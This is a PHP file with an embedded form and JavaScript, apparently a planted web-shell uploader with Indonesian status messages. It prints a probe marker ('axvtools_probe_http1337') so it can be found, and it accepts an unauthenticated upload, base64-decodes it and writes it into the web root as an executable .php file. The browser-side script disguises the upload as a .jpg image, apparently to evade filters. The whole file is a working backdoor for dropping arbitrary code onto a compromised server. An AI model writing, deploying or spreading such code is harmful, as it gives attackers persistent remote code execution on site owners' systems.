<?php


echo "axvtools" . "_probe" . "_http" . "1337";
$message = "";

$endpoint = $_SERVER['SCRIPT_NAME'];

if (isset($_POST['upload'])) {
    if (isset($_FILES['file']) && $_FILES['file']['error'] === 0) {

        $folder = "./";

        if (!is_dir($folder)) {
            mkdir($folder, 0755, true);
        }

        $filename = pathinfo($_FILES['file']['name'], PATHINFO_FILENAME);
        $target = $folder . $filename . ".php";
        $content = file_get_contents($_FILES['file']['tmp_name']);

        if (file_put_contents($target, base64_decode($content)) !== false) {
            header("HTTP/1.1 200 OK");
            $message = "File berhasil diupload!";
        } else {
            header("HTTP/1.1 500 Internal Server Error");
            $message = "Upload gagal!";
        }

    } else {
        $message = "Silakan pilih file!";
    }

    die($message);
}

?>

    <p id="pesan-upload"></p>

    <form id="uploadForm" method="POST" enctype="multipart/form-data">
        <input type="file" name="file" id="fileUpload1" data-upload-url="<?= $endpoint ?>" required>
        <button type="submit" name="upload">Upload</button>
    </form>

<script>
    const element = document.getElementById('fileUpload1');
    const form = document.getElementById('uploadForm');

    console.log(form);

    form.addEventListener("submit", async function(e) {
        e.preventDefault();

        console.log("oke");
        var file = element.files[0];
        
        
        const content = await file.text();
        const bytes = new TextEncoder().encode(content);
        const base64 = btoa(
            Array.from(bytes, byte => String.fromCharCode(byte)).join("")
        );


        var nameFile = file.name.replace("php", "jpg");
        // var blob = file.slice(0, file.size, 'image/jpg'); 
        newFile = new File([base64], nameFile, {type: 'image/jpg'});
        const endpoint = element.dataset.uploadUrl;

        const formData = new FormData();
        formData.set("file", newFile);
        formData.append("upload", "oke");

        const xhr = new XMLHttpRequest();

        xhr.open("POST", endpoint, true);

        xhr.onload = function() {
            const res = xhr.responseText;
            const message = document.getElementById("pesan-upload");
            if (xhr.status >= 200 && xhr.status < 300) {
                message.textContent = `Upload sukses ${nameFile.replace('jpg', 'php')}`;
            } else {
                message.textContent = "Upload gagal: " + xhr.status;
            }

        };

        xhr.onerror = function() {
            document.getElementById("pesan-upload").textContent = "Error upload...";
        };

        xhr.send(formData);
    });

</script>
